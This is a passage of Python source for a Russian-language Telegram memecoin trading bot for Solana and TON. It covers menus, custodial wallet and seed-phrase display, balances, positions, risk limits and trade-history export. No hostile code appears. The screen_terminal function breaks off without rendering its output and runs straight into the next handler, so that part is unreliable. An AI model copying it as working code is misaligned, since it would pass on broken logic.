    rows = [[Btn("график", url=TI.chart_url(mint, pair))]]
    if TI.is_ton(mint):
        rows[0].append(Btn("обзор", url=f"https://tonviewer.com/{mint}"))
    else:
        rows[0].append(Btn("обзор", url=f"https://solscan.io/token/{mint}"))
    inf = (pair or {}).get("info") or {}
    links = []
    for w in (inf.get("websites") or [])[:2]:
        u = w.get("url") if isinstance(w, dict) else str(w)
        if u:
            links.append(Btn("\U0001F310 " + "сайт", url=u))
    for sc in (inf.get("socials") or [])[:4]:
        u = sc.get("url")
        if u:
            t = (sc.get("type") or "link").lower()
            links.append(Btn(SOC_LABEL.get(t, "\U0001F517 ссылка"), url=u))
    for i in range(0, len(links), 2):
        rows.append(links[i:i + 2])
    return rows

# ---------------------------------------------------------------- клавиатуры
def stats_block(chain: str = "sol") -> str:
    if chain == "ton":
        try:
            return f"{DIV}\n<b>Сеть TON</b>\nTON: <b>${ton.price_usd():.2f}</b>"
        except Exception:
            return f"{DIV}\n<b>Сеть TON</b>"
    m = TI.sol_market()
    return (f"{DIV}\n"
            f"<b>Сеть Solana</b>\n"
            f"SOL: <b>${m['price']:.2f}</b>\n"
            f"сделок 24ч: <b>{m['tx'] / 1000:.0f}K</b>\n"
            f"объём 24ч: <b>${TI.compact(m['vol'])}</b>")

def kb_main(has_wallet: bool, chain: str = "sol", total: float = 0.0):
    rows = [
        [Btn(f"💎 Сеть: {'TON' if chain == 'ton' else 'Solana'}", "m:chain", None, "primary")],
        [Btn("Перевод", "m:tr", "coin", "primary"), Btn("Позиции", "m:pos", "pos", "primary")],
        [Btn(("Кошельки 💎 [%s]" % sol_str(total)) if has_wallet else "Мои кошельки",
             "m:wal", "wal", "primary")],
        [Btn("Купить токен", "m:buy", "buy", "success"), Btn("Продать токен", "m:sell", "sell", "danger")],
        [Btn("ИИ-советник", "m:ai", "emoji", "primary")],
        [Btn("Поиск токенов", None, "bolt", "primary", None, ""),
         Btn("По адресу", "m:search", "hist", "primary")],
        [Btn("Копитрейдинг", "m:copy", "star", "primary"), Btn("Снайпы", "m:snipe", "rocket", "danger")],
        [Btn("Избранное", "m:fav", "fav", "primary"), Btn("Сигналы", "m:alr", "bell", "primary")],
        [Btn("Лимитные ордера", "m:ord", "set", "primary")],
        [Btn("Лимитки", "m:lim", "sell", "primary"), Btn("Рефералка", "m:ref", "wal", "primary")],
        [Btn("Поддержка", "m:sos", "help", "success"), Btn("Настройки", "m:set", "set", "primary")],
        [Btn("Язык", "m:lang", "globe", "primary"), Btn("Гайд", "m:guide", "book", "primary")],
    ]
    if not has_wallet:
        rows.append([Btn("Подключить кошелёк", "m:add", "wal", "success")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_back(to: str = "m:main", plus=None):
    row = [Btn("Назад", to, "back", "primary")]
    if plus:
        row += plus
    row.append(Btn("Меню", "m:main", "home", "primary"))
    return InlineKeyboardMarkup(inline_keyboard=[row])

def kb_cancel():
    return InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Отмена", "m:main", "cross", "danger")]])

# ---------------------------------------------------------------- экраны
def _reset_in() -> str:
    import time as _t
    lt = _t.localtime()
    left = 86400 - (lt.tm_hour * 3600 + lt.tm_min * 60 + lt.tm_sec)
    return f"{left // 3600:02d}:{left % 3600 // 60:02d}"


async def screen_main(bot: Bot, uid: int, chat_id: int, note: str = ""):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            rows = W.list_for(c, cl["id"])
            used, limit, _ = _ai_quota(c, uid)
            return rows, used, limit
        finally:
            c.close()
    rows, ai_used, ai_limit = await asyncio.to_thread(work)
    _lim = "∞" if ai_limit >= 10 ** 9 else ai_limit
    chain = await asyncio.to_thread(chain_of, uid)
    rows = [w for w in rows if (w.get("chain") or "sol") == chain]

    def _tot():
        from concurrent.futures import ThreadPoolExecutor
        rpc = None if chain == "ton" else solana_client.connect(cfg.rpc_url)

        def one(w):
            hit = BALCACHE.get(w["address"])
            if hit and time.time() - hit[0] < 20:
                return hit[1]
            try:
                v = (ton.balance(w["address"]) if chain == "ton"
                     else (solana_client.sol_balance(rpc, w["address"]) or 0) / LAMPORTS)
            except Exception:
                v = 0.0
            BALCACHE[w["address"]] = (time.time(), v)
            return v

        with ThreadPoolExecutor(6) as ex:
            return sum(ex.map(one, rows))

    total = (await asyncio.to_thread(_tot)) if rows else 0.0
    if rows:
        ai_line = (f"{em('logo','💎')} ИИ: осталось <b>{max(0, ai_limit - ai_used)}</b> из {_lim}"
                   f" · обновление через <b>{_reset_in()}</b>")
    else:
        ai_line = (f"{em('logo','💎')} ИИ: осталось <b>{max(0, ai_limit - ai_used)}</b> из {_lim}\n"
                   "<i>после привязки кошелька — 20 в день</i>")
    net_line = ("терминал мемкоинов на TON" if chain == "ton"
                else "терминал мемкоинов на Solana")
    if not rows:
        text = (f"{em('logo','💎')} <b>PumpRadar</b>\n"
                f"<i>{net_line} · вход в один тап, выход по стопу</i>\n"
                f"{stats_block(chain)}\n{DIV}\n"
                "<b>Что внутри</b>\n"
                f"{em('bolt','⚡️')} снайпы свежих минтов по твоим фильтрам\n"
                f"{em('star','⭐️')} копитрейдинг чужих кошельков\n"
                f"{em('set','⚙️')} лимитки и трейлинг — риск держится сам\n"
                f"{em('bell','🔔')} алерты по цене и капитализации\n"
                f"{em('logo','💎')} ИИ-советник по каждому токену\n"
                f"{em('hist','📊')} карта токена со всеми проверками за пару секунд\n"
                f"{em('trade','🎯')} сделка одним тапом прямо с карты\n"
                f"{DIV}\n"
                f"{em('shield','🛡️')} <b>Перед каждой покупкой проверяем</b>\n"
                f"{em('lock','🔐')} права минта и заморозки — не дадут запечатать\n"
                f"{em('drop','💧')} ликвидность и замок LP\n"
                f"{em('whale','🐋')} топ-холдеры и дев-кошелёк\n"
                f"{em('link','🔗')} соцсети и свежесть минта\n"
                f"{DIV}\n"
                f"{ai_line}\n"
                f"{em('coin','🪙')} низкие комиссии, покупка бесплатно\n"
                f"{DIV}\n"
                "<i>Подключи кошелёк — и весь экран станет торговым.</i>")
        await render(bot, chat_id, uid, (note + "\n\n" if note else "") + text, kb_main(False, chain, 0.0), photo=True)
        return

    head = [f"{em('logo','💎')} <b>PumpRadar</b> · {chain.upper()}",
            "<i>«Вход в один тап, выход по стопу»</i>",
            stats_block(chain), DIV]
    if note:
        head += [note, DIV]
    head.append(f"{em('coin','🪙')} <b>всего на кошельках:</b> {sol_str(total)} {unit_of(chain)}")
    head.append(f"{em('wal','👛')} <b>Кошельки</b> · {len(rows)}")
    for w in rows[:2]:
        head.append(f"<code>{short(w['address'], 6)}</code>")
    if len(rows) > 2:
        head.append(f"<i>и ещё {len(rows) - 2}</i>")
    head += [DIV, ai_line, f"{em('coin','🪙')} низкие комиссии, покупка бесплатно", DIV,
             "<i>Копитрейдинг копирует чужой кошелёк, Снайпы ловят свежие минты "
             "по твоим фильтрам, Лимитки держат риск.</i>"]
    await render(bot, chat_id, uid, "\n".join(head), kb_main(True, chain, total), photo=True)


async def screen_terminal(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            ws = W.list_for(c, cl["id"])
            pos = [dict(r) for r in _open_rows(c, uid)]
            return ws, pos
        finally:
            c.close()
    ws, pos = await asyncio.to_thread(work)

    rpc = solana_client.connect(cfg.rpc_url)

    def _agg():
        from concurrent.futures import ThreadPoolExecutor
        def one_bal(w):
            try:
                if (w.get("chain") or "sol") == "ton":
                    return ton.balance(w["address"])
                return solana_client.sol_balance(rpc, w["address"]) or 0
            except Exception:
                return 0
        def one_val(r):
            try:
                v = Pos.current_value(rpc, r)
                base = r["spent_lamports"] / LAMPORTS
                return (v - base) / base * 100 if base else 0.0
            except Exception:
                return 0.0
        with ThreadPoolExecutor(6) as ex:
            tot = sum(ex.map(one_bal, ws))
            acc = sum(ex.map(one_val, pos))
        return tot, acc

    total, pnl_sum = await asyncio.to_thread(_agg)
    avg = pnl_sum / len(pos) if pos else 0.0

    text = (f"{em('bolt','⚡️')} <b>Терминал</b>\n{DIV}\n"
            f"TON: <b>${ton.price_usd():.2f}</b>\n"
            f"на кошельках: <b>{sol_str(total)} {unit_of(chain_of(uid))}</b>\n"
            f"кошельков: <b>{len(ws)}</b> · позиций: <b>{len(pos)}</b>\n"
            f"средний PnL: <b>{avg:+.2f}%</b>\n{DIV}\n"
            "<i>Покупка в два тапа, продажа по 25/50/100%, закрытие — из позиций.</i>")
@dp.callback_query(F.data == "slipx")
async def cb_slipx(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await state.set_state(S.slip_val)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('bolt','⚡️')} <b>Своё проскальзывание</b>\n{DIV}\n"
                 "Введи процент от 0.1 до 50.\n<i>например 7.5</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Назад", f"res:{STATE_DATA.get(cb.from_user.id, {}).get('mint')}" if STATE_DATA.get(cb.from_user.id, {}).get("mint") else "set:slip", "hist", "primary")]]))

@dp.message(S.slip_val, ~F.text.startswith("/"))
async def st_slip_val(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        p = float((m.text or "").replace(",", ".").replace("%", "").strip())
        if not 0.1 <= p <= 50:
            raise ValueError
    except ValueError:
        await render(m.bot, chat_id, uid, f"{em('cross','❌')} Нужно число от 0.1 до 50.", kb_cancel())
        return

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            _set_limit(c, cl["id"], "slippage_bps", int(round(p * 100)))
        finally:
            c.close()

    await asyncio.to_thread(work)
    await state.clear()
    back = STATE_DATA.get(uid, {}).pop("slip_back", None) or STATE_DATA.get(uid, {}).get("mint")
    if back:
        await show_card(m.bot, uid, chat_id, back)
    else:
        await screen_limits(m.bot, uid, chat_id, f"проскальзывание {p:g}%")

async def screen_limits(bot: Bot, uid: int, chat_id: int, note: str = "", back_to: str = ""):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return _limits(c, cl["id"])
        finally:
            c.close()
    lim = await asyncio.to_thread(work)
    unit = unit_of(chain_of(uid))
    unit = unit_of(chain_of(uid))
    text = (f"{em('set','⚙️')} <b>Лимиты риска</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<i>автозакрытие выключено по умолчанию — включаешь сам, если нужно</i>\n\n"
            + (f"стоп-лосс: <b>{lim['stop_loss_pct']:.0f}%</b>\n"
               "<i>закроет позицию, когда просадка дойдёт до этой отметки — страховка от слива в ноль</i>\n\n"
               if lim.get("stop_loss_pct") else
               "стоп-лосс: <b>выкл</b>\n<i>жми «Стоп-лосс» и выбери процент, чтобы включить</i>\n\n")
            + (f"тейк-профит: <b>{lim['take_profit_pct']:.0f}%</b>\n"
               "<i>закроет на росте и заберёт профит без тебя</i>\n\n"
               if lim.get("take_profit_pct") else
               "тейк-профит: <b>выкл</b>\n<i>жми «Тейк-профит» и выбери процент, чтобы включить</i>\n\n") +
            f"макс. позиция: <b>{sol_str(lim['max_position_lamports'] / LAMPORTS)} {unit}</b>\n"
            "<i>потолок на одну покупку — больше бот не спишет</i>\n\n"
            f"дневной лимит: <b>{sol_str(lim['daily_volume_lamports'] / LAMPORTS)} {unit}</b>\n"
            f"<i>сколько всего {unit} можно вложить за сутки</i>\n\n"
            f"дневной стоп: <b>{sol_str(lim['daily_loss_lamports'] / LAMPORTS)} {unit}</b>\n"
            "<i>при таком минусе за сутки новые входы встанут. Открытые позиции сами не закроются — их ведут стоп-лосс и тейк</i>\n\n"
            f"проскальзывание: <b>{(lim.get('slippage_bps') or 800) / 100:g}%</b>\n"
            "<i>допуск по цене: мало — сделка не пройдёт, много — зайдёшь дорого</i>\n\n"
            "<i>газ: держи на коше запас TON — он вернётся после сделки</i>\n"
            + (f"трейлинг: <b>{lim['trail_pct']:.0f}%</b>\n<i>стоп ползёт за ценой вверх и фиксирует профит на развороте</i>"
               if (lim.get('trail_pct') or 0) > 0 else "трейлинг: <b>выкл</b>\n<i>стоп стоит на месте</i>"))
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Стоп-лосс", "set:sl", "sell", "primary"), Btn("Тейк-профит", "set:tp", "buy", "primary")],
        [Btn("Макс. позиция", "set:max", "coin", "primary"), Btn("Дневной лимит", "set:day", "coin", "primary")],
        [Btn("Дневной стоп", "set:loss", "cross", "danger")],
        [Btn("Проскальзывание", "set:slip", "bolt", "primary")],
        [Btn("Трейлинг-стоп", "set:trail", "pos", "primary")],
        [Btn("Меню", "m:main", "home", "primary")]])
    if back_to:
        kb.inline_keyboard.insert(0, [Btn("Назад", back_to, "back", "primary")])
    await render(bot, chat_id, uid, text, kb)

BALCACHE = {}

async def balance_of(addr: str, chain: str = "sol") -> str:
    import time as _t
    unit = "TON" if chain == "ton" else "SOL"
    hit = BALCACHE.get(addr)
    if hit and _t.time() - hit[0] < 30:
        return f"{sol_str(hit[1])} {unit}"
    try:
        if chain == "ton":
            _ha = await asyncio.to_thread(_ton_heal, addr)
            v = await asyncio.to_thread(ton.balance, _ha)
        else:
            v = (await asyncio.to_thread(B.snapshot, solana_client.connect(cfg.rpc_url), addr))["sol"]
        hit = BALCACHE.get(addr)
        if v <= 0 and hit and hit[1] > 0:
            v = hit[1]
        BALCACHE[addr] = (_t.time(), v)
        return f"{sol_str(v)} {unit}"
    except Exception:
        return "—"

async def screen_wallets(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return W.list_for(c, cl["id"])
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    chain = await asyncio.to_thread(chain_of, uid)
    rows = [w for w in rows if (w.get("chain") or "sol") == chain]
    cur = STATE_DATA.get(uid, {}).get("wid") or await _active_wid(uid)
    rows.sort(key=lambda w: 0 if w["id"] == cur else 1)
    rpc = solana_client.connect(cfg.rpc_url)

    async def _bal(addr):
        return await balance_of(addr, chain)

    show = rows[:8]
    bals = await asyncio.gather(*[_bal(w["address"]) for w in show])
    lines = [f"{em('wal','👛')} <b>Мои кошельки</b> · {len(rows)} · {chain.upper()}", DIV,
             "<i>отмеченный — текущий, им идут сделки</i>"]
    kb = []
    for w, bal in zip(show, bals):
        mark = "✅ " if w["id"] == cur else ""
        lines.append(f"{mark}<code>{short(w['address'], 8)}</code> · {bal}")
        kb.append([Btn(f"{'● ' if w['id'] == cur else ''}{w['label'] or short(w['address'], 6)} · {bal}",
                       f"w:{w['id']}", "wal", "success" if w["id"] == cur else "primary")])
    kb.append([Btn("Подключить кошелёк", "m:add", "buy", "success")])
    kb.append([Btn("Меню", "m:main", "home")])
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=kb))

@dp.callback_query(F.data.startswith("bals:"))
async def cb_bals(cb: CallbackQuery):
    wid = int(cb.data[5:])
    await cb.answer("обновляю…")
    def work():
        c = _conn()
        try:
            return dict(own(c, cb.from_user.id, wid))
        finally:
            c.close()
    try:
        w = await asyncio.to_thread(work)
        chain = await asyncio.to_thread(chain_of, cb.from_user.id)
        if chain == "ton":
            _ha = await asyncio.to_thread(_ton_heal, w["address"])
            v = await asyncio.to_thread(ton.balance, _ha)
        else:
            v = (await asyncio.to_thread(B.snapshot, solana_client.connect(cfg.rpc_url), w["address"]))["sol"]
        BALCACHE[w["address"]] = (__import__("time").time(), v)
    except Exception as e:
        await cb.answer(f"не вышло: {str(e)[:60]}", show_alert=True)
    await screen_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, wid)

async def screen_wallet(bot: Bot, uid: int, chat_id: int, wid: int, note: str = ""):
    def work():
        c = _conn()
        try:
            return dict(own(c, uid, wid))
        finally:
            c.close()
    try:
        w = await asyncio.to_thread(work)
    except Exception:
        await screen_wallets(bot, uid, chat_id)
        return
    chain = await asyncio.to_thread(chain_of, uid)
    unit = "TON" if chain == "ton" else "SOL"
    cur = STATE_DATA.get(uid, {}).get("wid") or await _active_wid(uid)
    is_cur = cur == wid
    hit = BALCACHE.get(w["address"])
    if not hit:
        await balance_of(w["address"], chain)
        hit = BALCACHE.get(w["address"])
    bal = f"{sol_str(hit[1])} {unit}" if hit else "—"
    text = (f"{em('wal','👛')} <b>{w['label'] or 'Кошелёк'}</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + (f"{em('check','✅')} <b>кошелёк для сделок</b>\n" if is_cur else "")
            + f"<code>{w['address']}</code>\n\n"
            f"баланс: <b>{bal}</b>\n"
            "<i>сделки, перевод и вывод идут с него</i>")
    kb = []
    if not is_cur:
        kb.append([Btn("Выбрать для сделок", f"wsel:{wid}", "check", "success")])
    kb.append([Btn("Обновить баланс", f"bals:{wid}", "coin", "primary"),
               Btn("Перевод", f"tw:{wid}", "coin", "primary")])
    if chain == "ton":
        kb.append([Btn("Tonscan", f"https://tonscan.org/address/{w['address']}", "hist", "primary",
                       f"https://tonscan.org/address/{w['address']}")])
    else:
        kb.append([Btn("Solscan", f"https://solscan.io/account/{w['address']}", "hist", "primary",
                       f"https://solscan.io/account/{w['address']}")])
    kb.append([Btn("Удалить", f"del:{wid}", "cross", "danger")])
    kb.append([Btn("К списку", "m:wal", "wal", "primary")])
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=kb))

@dp.callback_query(F.data.startswith("wsel:"))
async def cb_wsel(cb: CallbackQuery):
    wid = int(cb.data[5:])
    uid = cb.from_user.id
    STATE_DATA.setdefault(uid, {})["wid"] = wid

    def _s():
        c = _conn()
        try:
            ensure_client(c, uid)
            c.execute("UPDATE clients SET active_wallet = ? WHERE telegram_id = ?", (wid, uid))
            c.commit()
        finally:
            c.close()
    try:
        await asyncio.to_thread(_s)
    except Exception:
        pass
    await cb.answer("выбран")
    await screen_wallet(cb.bot, uid, cb.message.chat.id, wid,
                        f"{em('check','✅')} выбран для сделок")


async def screen_phrase(bot: Bot, uid: int, chat_id: int, wid: int):
    def work():
        c = _conn()
        try:
            own(c, uid, wid)
            return W.reveal_mnemonic(c, cfg, wid)
        finally:
            c.close()
    try:
        phrase = await asyncio.to_thread(work)
    except Exception as e:
        await render(bot, chat_id, uid,
                     f"{em('cross','❌')} Не удалось расшифровать\n<code>{str(e)[:120]}</code>", kb_back())
        return
    await render(bot, chat_id, uid,
                 f"{em('set','⚙️')} <b>Сид-фраза</b>\n{DIV}\n<code>{esc(phrase)}</code>\n\n"
                 "<i>сохрани и удали сообщение</i>", kb_back())

async def screen_balance(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return W.list_for(c, cl["id"])
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    chain = await asyncio.to_thread(chain_of, uid)
    rows = [w for w in rows if (w.get("chain") or "sol") == chain]
    if not rows:
        await screen_need_wallet(bot, uid, chat_id, "balance")
        return
    rpc = solana_client.connect(cfg.rpc_url)
    unit = "TON" if chain == "ton" else "SOL"

    async def _b(addr):
        try:
            if chain == "ton":
                _ha = await asyncio.to_thread(_ton_heal, addr)
                return await asyncio.to_thread(ton.balance, _ha)
            return (await asyncio.to_thread(B.snapshot, rpc, addr))["sol"]
        except Exception:
            return 0.0

    show = rows[:6]
    vals = await asyncio.gather(*[_b(w["address"]) for w in show])
    total = 0.0
    lines = [f"{em('coin','🪙')} <b>Баланс</b>", DIV]
    for w, v in zip(show, vals):
        total += v
        lines.append(f"<code>{short(w['address'], 6)}</code> · <b>{sol_str(v)} {unit}</b>")
    lines += [DIV, f"всего: <b>{sol_str(total)} {unit}</b>"]
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Кошельки", "m:wal", "wal", "primary")],
        [Btn("Меню", "m:main", "home")]]))

async def screen_positions(bot: Bot, uid: int, chat_id: int, page: int = 0):
    if not _PW_ON[0]:
        _PW_ON[0] = True
        asyncio.create_task(_pnl_warm())
    STATE_DATA.setdefault(uid, {})["scr"] = "pos"
    def work():
        c = _conn()
        try:
            return [dict(r) for r in _open_rows(c, uid)]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    _total = len(rows)
    _pages = max(1, (_total + 7) // 8)
    if page < 0:
        page = 0
    if page >= _pages:
        page = _pages - 1
    part = rows[page * 8:(page + 1) * 8]
    _pg = (" · стр. %d/%d" % (page + 1, _pages)) if _pages > 1 else ""
    lines = [f"{em('pos','📊')} <b>Позиции</b> · {_total}{_pg}", DIV]
    if not rows:
        lines.append("<i>открытых позиций нет</i>")
        await render(bot, chat_id, uid, "\n".join(lines), kb_back())
        return
    _u = unit_of(chain_of(uid))
    _usd = 0.0
    if _USDC["t"] and time.time() - _USDC["t"] < 30:
        _usd = _USDC["v"]
    else:
        try:
            _usd = float(await asyncio.to_thread(ton.price_usd)) or 0.0
            if _usd:
                _USDC["v"], _USDC["t"] = _usd, time.time()
        except Exception:
            _usd = 0.0

    def _calc(_part):
        from concurrent.futures import ThreadPoolExecutor

        def one(p):
            spent = (p["spent_lamports"] or 0) / LAMPORTS
            hit = _PNLC.get(p["id"])
            if hit and time.time() - hit[0] < 180:
                return spent, hit[1], hit[2]
            try:
                cur_ton = float(Pos.current_price_ton(p) or 0)
                if not cur_ton and _usd:
                    try:
                        cur_ton = float(TI.snapshot(p["mint"]).get("price") or 0) / _usd
                    except Exception:
                        cur_ton = 0.0
                if not cur_ton:
                    try:
                        _a2 = float(p["amount_raw"] or 0) / (10 ** int(p["token_decimals"] or 9))
                        _g2 = float(Pos.current_gross(None, p) or 0)
                        if _g2 > 0 and _a2 > 0:
                            cur_ton = _g2 / _a2
                    except Exception:
                        cur_ton = 0.0
                ent = float(p["entry_price"] or 0)
                if not ent:
                    ent = Pos.entry_price(p["spent_lamports"], p["amount_raw"],
                                          p["token_decimals"] or 9) or 0
                if cur_ton and ent:
                    dd = (cur_ton - ent) / ent * 100
                    pnl = " %s%.0f%%" % ("+" if dd >= 0 else "", dd)
                    _PNLC[p["id"]] = (time.time(), pnl, dd)
                    return spent, pnl, dd
            except Exception:
                pass
            return spent, "", 0.0

        with ThreadPoolExecutor(8) as ex:
            return list(ex.map(one, _part))

    def _paint(vals):
        out = [f"{em('pos','📊')} <b>Позиции</b> · {_total}{_pg}", DIV]
        kb2 = []
        tsp = tval = 0.0
        for p, (spent, pnl, dd) in zip(part, vals):
            if pnl:
                tsp += spent
                tval += spent * (1 + dd / 100)
            _dlt = spent * dd / 100
            _dt = (" · %s%s" % ("+" if _dlt >= 0 else "−", sol_str(abs(_dlt)))) if pnl else ""
            kb2.append([Btn("#%d %s · %s%s" % (
                p["id"], (_SYM.get(p["mint"]) or short(p["mint"], 4))[:12], pnl or "—", _dt),
                            "p:%d" % p["id"], "coin", "primary")])
        if tsp:
            tp = (tval - tsp) / tsp * 100
            out.insert(2, "вложено <b>%s %s</b> · PnL <b>%+.1f%%</b>"
                       % (sol_str(tsp), _u, tp))
        if _pages > 1:
            _nav = []
            if page > 0:
                _nav.append(Btn("◀", "pospg:%d" % (page - 1), None, "primary"))
            _nav.append(Btn("%d/%d" % (page + 1, _pages), "pospg:%d" % page, None, "primary"))
            if page < _pages - 1:
                _nav.append(Btn("▶", "pospg:%d" % (page + 1), None, "primary"))
            kb2.append(_nav)
        kb2.append([Btn("Обновить", "m:pos", "set", "primary")])
        kb2.append([Btn("История", "m:hist", "hist", "primary")])
        kb2.append([Btn("Меню", "m:main", "home")])
        return out, kb2

    _tail = "\n\n<i>нажми на позицию, чтобы продать</i>"
    _vals = []
    _need = False
    for p in part:
        hit = _PNLC.get(p["id"])
        if hit:
            _vals.append(((p["spent_lamports"] or 0) / LAMPORTS, hit[1], hit[2]))
            if time.time() - hit[0] >= 120:
                _need = True
        else:
            _vals.append(((p["spent_lamports"] or 0) / LAMPORTS, "", 0.0))
            _need = True
    _o, _k = _paint(_vals)
    await render(bot, chat_id, uid, "\n".join(_o) + _tail,
                 InlineKeyboardMarkup(inline_keyboard=_k))
    asyncio.create_task(_card_warm(uid, [p["id"] for p in part[:3]]))
    if _need:
        try:
            _v2 = await asyncio.to_thread(_calc, part)
            if _v2 != _vals and STATE_DATA.get(uid, {}).get("scr") == "pos":
                _o2, _k2 = _paint(_v2)
                await render(bot, chat_id, uid, "\n".join(_o2) + _tail,
                             InlineKeyboardMarkup(inline_keyboard=_k2))
        except Exception:
            pass

@dp.callback_query(F.data.startswith("pospg:"))
async def cb_pospg(cb: CallbackQuery):
    try:
        await cb.answer()
    except Exception:
        pass
    try:
        n = int(cb.data.split(":", 1)[1] or 0)
    except Exception:
        n = 0
    await screen_positions(cb.bot, cb.from_user.id, cb.message.chat.id, n)

@dp.callback_query(F.data == "m:hist")
async def cb_hist(cb: CallbackQuery):
    uid = cb.from_user.id
    await cb.answer()

    def work():
        c = _conn()
        try:
            return [dict(r) for r in c.execute(
                "SELECT p.*, w.chain AS ch FROM positions p JOIN wallets w ON w.id = p.wallet_id"
                " JOIN clients cl ON cl.id = w.client_id"
                " WHERE cl.telegram_id = ? AND p.status != 'open'"
                " ORDER BY p.id DESC LIMIT 12", (uid,))]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = [f"{em('hist', '📊')} <b>История</b> · {len(rows)}", DIV]
    if not rows:
        lines.append("<i>закрытых сделок нет</i>")
    win = loss = unk = 0
    for r in rows:
        spent = int(r["spent_lamports"] or 0)
        _p = r["pnl_lamports"]
        if not spent or _p is None or int(_p) == 0:
            unk += 1
            _t = "—"
        else:
            _pn = int(_p) / spent * 100
            if _pn >= 0:
                win += 1
            else:
                loss += 1
            _t = "%+.1f%%" % _pn
        lines.append(f"#{r['id']} <code>{short(r['mint'], 5)}</code> · "
                     f"{sol_str(spent / LAMPORTS)} {unit_of(r['ch'] or 'sol')} · <b>{_t}</b>")
    if rows:
        lines += [DIV, f"плюс: <b>{win}</b> · минус: <b>{loss}</b>"
                  + (f" · без данных: <b>{unk}</b>" if unk else "")]
    await render(cb.bot, cb.message.chat.id, uid, "\n".join(lines),
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Позиции", "m:pos", "pos", "primary"), Btn("Меню", "m:main", "home", "primary")]]))


async def screen_settings(bot: Bot, uid: int, chat_id: int, note: str = ""):
    text = (f"{em('set','⚙️')} <b>Настройки</b>\n{DIV}\n"
            + (f"{note}\n{DIV}\n" if note else "")
            + "<i>риск-параметры, язык и история — кнопками ниже</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Лимиты риска", "m:lim", "sell", "primary")],
        [Btn("💎 Сеть", "m:chain", None, "primary")],
        [Btn("Язык", "m:lang", "globe", "primary"), Btn("История", "m:hist", "hist", "primary")],
        [Btn("Часовой пояс", "m:tz", "shield", "primary")],
        [Btn("Гайд", "m:guide", "help", "primary")],
        [Btn("Моя статистика", "m:prof", "pos", "primary")],
        [Btn("Меню", "m:main", "home", "primary")]])
    await render(bot, chat_id, uid, text, kb)

async def screen_tz(bot: Bot, uid: int, chat_id: int):
    cur = await asyncio.to_thread(tz_of, uid)

    def _b(v, label):
        on = v == cur
        return Btn(("\u2022 " if on else "") + label, f"tz:{v}", "globe", "success" if on else "primary")

    rows = [[_b(0, "UTC"), _b(120, "+2"), _b(180, "МСК +3")],
            [_b(240, "+4"), _b(300, "+5"), _b(360, "+6")],
            [_b(420, "+7"), _b(480, "+8"), _b(540, "+9")],
            [_b(600, "+10"), _b(660, "+11"), _b(720, "+12")],
            [Btn("Назад", "m:set", "back", "primary")]]
    await render(bot, chat_id, uid,
                 f"{em('globe','🌐')} <b>Часовой пояс</b>\n{DIV}\n"
                 f"сейчас: <b>{cur // 60:+d}</b> от UTC\n"
                 "<i>время в карточках и на графике считается по нему</i>",
                 InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data == "m:tz")
async def cb_tz(cb: CallbackQuery):
    await cb.answer()
    await screen_tz(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data.startswith("tz:"))
async def cb_tz_set(cb: CallbackQuery):
    try:
        v = int(cb.data[3:])
    except ValueError:
        await cb.answer()
        return

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, cb.from_user.id)
            c.execute("UPDATE clients SET tz_min = ? WHERE id = ?", (v, cl["id"]))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    await cb.answer("сохранено")
    await screen_tz(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data == "hist:csv")
async def cb_csv(cb: CallbackQuery):
    uid = cb.from_user.id
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return c.execute(
                """SELECT mint, status, entry_price, spent_lamports, opened_at, closed_at\n                   FROM positions WHERE wallet_id IN\n                   (SELECT id FROM wallets WHERE client_id = ?) ORDER BY id DESC""",
                (cl["id"],)).fetchall()
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    if not rows:
        await cb.answer("сделок пока нет")
        return
    path = f"/tmp/trades_{uid}.csv"
    with open(path, "w", encoding="utf-8") as f:
        f.write("mint,status,entry_price,spent_sol,opened_at,closed_at\n")
        for r in rows:
            f.write(f"{r['mint']},{r['status']},{r['entry_price'] or ''},"
                    f"{(r['spent_lamports'] or 0) / LAMPORTS},{r['opened_at'] or ''},{r['closed_at'] or ''}\n")
    await cb.answer()
    await cb.bot.send_document(uid, FSInputFile(path), caption="история сделок")

async def screen_profile(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return c.execute("SELECT pnl_lamports, spent_lamports FROM positions WHERE wallet_id IN (SELECT id FROM wallets WHERE client_id = ?) AND status != 'open'", (cl["id"],)).fetchall()
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
